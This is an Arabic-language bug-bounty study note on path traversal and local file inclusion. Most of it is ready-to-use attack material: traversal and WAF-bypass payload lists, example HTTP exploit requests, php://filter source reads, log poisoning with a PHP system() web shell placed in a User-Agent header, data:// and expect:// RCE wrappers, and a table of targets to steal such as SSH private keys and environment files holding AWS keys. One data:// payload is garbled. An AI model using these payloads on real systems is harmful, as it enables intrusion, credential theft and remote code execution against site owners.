> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[07-server-side-vulnerabilities/README|🖥️ ثغرات جانب الخادم]] / [[07-server-side-vulnerabilities/03-file-upload-and-traversal/README|📁 03-file-upload-and-traversal]]

---

# 📂 تخطي المسارات وتضمين الملفات المحلية (Path Traversal & LFI)

> **المرحلة**: 07.3 | **الخطورة**: High / Critical | **متوسط المكافأة**: $1,500 - $6,000

---

## ⚡ فحص سريع في 60 ثانية
في أي معامل لتحميل أو قراءة ملف (`file=`, `path=`, `doc=`, `page=`, `template=`):

### 1. الحمولات الكلاسيكية:
```
../../../../etc/passwd
..\..\..\..\windows\win.ini
```

### 2. التجاوزات عند الفلترة البسيطة:
- **تكرار النقاط والشرطات**: `....//....//....//etc/passwd` (إذا كان السيرفر يحذف `../` مرة واحدة).
- **الترميز المزدوج (Double URL Encoding)**: `%252e%252e%252fetc%252fpasswd`.
- **ترميز النقطة (Unicode Encoding)**: `..%c0%afetc%c0%afpasswd`.
- **تجاوز امتداد الملف الإجباري عبر Null Byte**: `../../../../etc/passwd%00.png`.

---

## 🔍 1. الاستطلاع الموجه لثغرة LFI: أين تجدها وكيف تبحث عنها؟

ثغرة **LFI / Path Traversal** تحدث في أي مكان يقرأ فيه السيرفر ملفاً من القرص الصلب بناءً على مدخلات المستخدم أو مسار الرابط.

### أ) الفحص المباشر من متصفح Firefox (بدون أي أداة)
1. **خدعة فتح الصور والملفات في تبويب جديد**:
   - انقر بالزر الأيمن على أي صورة أو أيقونة أو ملف PDF في الموقع واختر **Open Image in New Tab**.
   - إذا وجدت الرابط يحتوي على اسم ملف مثل:
     `https://target.com/api/v1/image?name=avatar.png` أو `https://target.com/download/report.pdf`
   - استبدل اسم الملف فوراً بـ `../../../../etc/passwd`.
2. **خدعة البروكسي والمحرك الخلفي (`..;/` و `static../`)**:
   - إذا كان الموقع يعمل بـ **Java (Tomcat / Spring / Jetty)** خلف Nginx، جرب في شريط العنوان:
     ```
     https://target.com/static/..;/WEB-INF/web.xml
     https://target.com/app/..;/..;/..;/..;/etc/passwd
     ```
   - إذا كان الموقع يعمل بـ **Nginx**، جرب خدعة غياب الشرطة المائلة (Off-by-Slash) على مجلدات الصور والملفات الثابتة:
     ```
     https://target.com/static../.env
     https://target.com/assets../etc/passwd
     ```
   - 📖 للشرح الهندسي الكامل لهذه الحيل راجع: [[01-reconnaissance/browser-engine-and-url-tricks|🦊 أسرار المتصفح وخدعة ..;/ وكشف المحرك]].

### ب) استخراج معاملات LFI من الروابط المجمعة
```bash
grep -Ei "(\?|\&)(file|path|doc|document|folder|root|pg|style|pdf|template|php_path|Include|page|lang|view|content|layout|mod|conf)=" all_urls_clean.txt > lfi_candidates.txt
```

---

## 💥 2. كيفية الاستغلال خطوة بخطوة (Step-by-Step Exploitation)

### السيناريو 1: قراءة ملفات النظام في Linux / Windows
الطلب الأصلي في Burp Repeater:
```http
GET /api/v1/export/download?filename=invoice_2026.pdf HTTP/1.1
Host: app.target.com
```
طلب الاستغلال:
```http
GET /api/v1/export/download?filename=../../../../../../../etc/passwd HTTP/1.1
Host: app.target.com
```

### السيناريو 2: قراءة الكود المصدري لتطبيقات PHP عبر `php://filter`
في تطبيقات PHP، إذا حاولت تضمين ملف `.php` عادي (مثل `config.php`)، سيقوم السيرفر **بتنفيذه** بدلاً من طباعة الكود المصدري لك.  
**الحل**: إجبار PHP على تشفير الملف بـ Base64 قبل عرضه، ثم فك التشفير عندك!

```http
GET /index.php?page=php://filter/convert.base64-encode/resource=config.php HTTP/1.1
Host: target.com
```
ثم فك تشفير النص العائد في الطرفية:
```bash
echo "PD9waHAgJGRiX3Bhc3MgPSAiU3VwZXJTZWNyZXQxMjMiOyA/Pg==" | base64 -d
```

### السيناريو 3: تحويل LFI إلى تنفيذ أوامر عن بعد (LFI to RCE)
1. **عبر تسميم ملفات السجلات (Log Poisoning)**:
   - حاول قراءة ملف سجل Nginx أو Apache عبر LFI:
     `?file=../../../../var/log/nginx/access.log` أو `/var/log/apache2/access.log`
   - إذا ظهرت لك السجلات، أرسل طلباً في Burp Repeater وغير ترويسة `User-Agent` إلى كود PHP:
     ```http
     User-Agent: <?php system($_GET['cmd']); ?>
     ```
   - الآن اطلب ملف السجل مرة أخرى مع تمرير الأمر:
     `?file=../../../../var/log/nginx/access.log&cmd=id`
2. **عبر ملفات `/proc/self/environ` أو `/proc/self/fd/`**:
   - قراءة متغيرات البيئة التي قد تحتوي على مفاتيح AWS وقاعدة البيانات:
     `?file=../../../../proc/self/environ`

---

## 🛠️ 3. ترسانة حمولات التجاوز الشاملة (LFI Bypass Payloads)

```
..%252f..%252f..%252fetc/passwd

# 1. التجاوز الأساسي والعميق
../../../../../../../../etc/passwd
..\..\..\..\..\..\..\..\windows\win.ini

# 2. عندما يشترط السيرفر أن يبدأ المسار بمجلد معين (مثل /var/www/images/)
/var/www/images/../../../../etc/passwd
images/../../../../etc/passwd

# 3. تجاوز حذف "../" غير المتكرر
....//....//....//....//etc/passwd
..././..././..././..././etc/passwd
....\/....\/....\/....\/etc/passwd

# 4. تجاوز فلاتر البروكسي (Nginx / Tomcat / Spring)
..;/..;/..;/..;/etc/passwd
..;/..;/WEB-INF/web.xml

# 5. الترميز المزدوج واليونيكود (لتجاوز WAF مثل Cloudflare)
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd
%252e%252e%252f%252e%252e%252fetc%252fpasswd
..%c0%af..%c0%af..%c0%afetc%c0%afpasswd
..%ef%bc%8f..%ef%bc%8f..%ef%bc%8fetc%ef%bc%8fpasswd

# 6. أغلفة PHP الخطيرة (PHP Wrappers for RCE & Source Read)
php://filter/convert.base64-encode/resource=index.php
php://filter/read=string.rot13/resource=index.php
data://text/plain;base64,PD9waHAgc3lzdGVt($_GET['cmd']);Pz4=&cmd=id
expect://id
```

---

## 📂 أهم الملفات الحساسة التي تجرب قراءتها عند اكتشاف LFI

| النظام / الإطار | المسار الحساس | ماذا يحتوي؟ |
|---|---|---|
| **Linux أساسي** | `/etc/passwd` , `/etc/hosts` | التأكد من وجود الثغرة ومعرفة أسماء المستخدمين والشبكة الداخلية |
| **متغيرات البيئة (الكنز)** | `/proc/self/environ` , `/proc/self/cmdline` | مفاتيح AWS، كلمات سر قواعد البيانات، ومسار تشغيل التطبيق |
| **مفاتيح SSH** | `/root/.ssh/id_rsa` , `/home/ubuntu/.ssh/id_rsa` | مفتاح الدخول المباشر للسيرفر |
| **Java / Tomcat / Spring** | `WEB-INF/web.xml` , `WEB-INF/classes/application.properties` | هيكلة مسارات التطبيق المخفية وكلمات سر قواعد البيانات |
| **Nginx / Apache** | `/etc/nginx/nginx.conf` , `/etc/apache2/sites-enabled/000-default.conf` | معرفة المسارات الحقيقية للكود المصدري على السيرفر |
| **Windows** | `C:\Windows\win.ini` , `C:\inetpub\wwwroot\web.config` | إعدادات سيرفر IIS وكلمات السر في بيئة ويندوز |
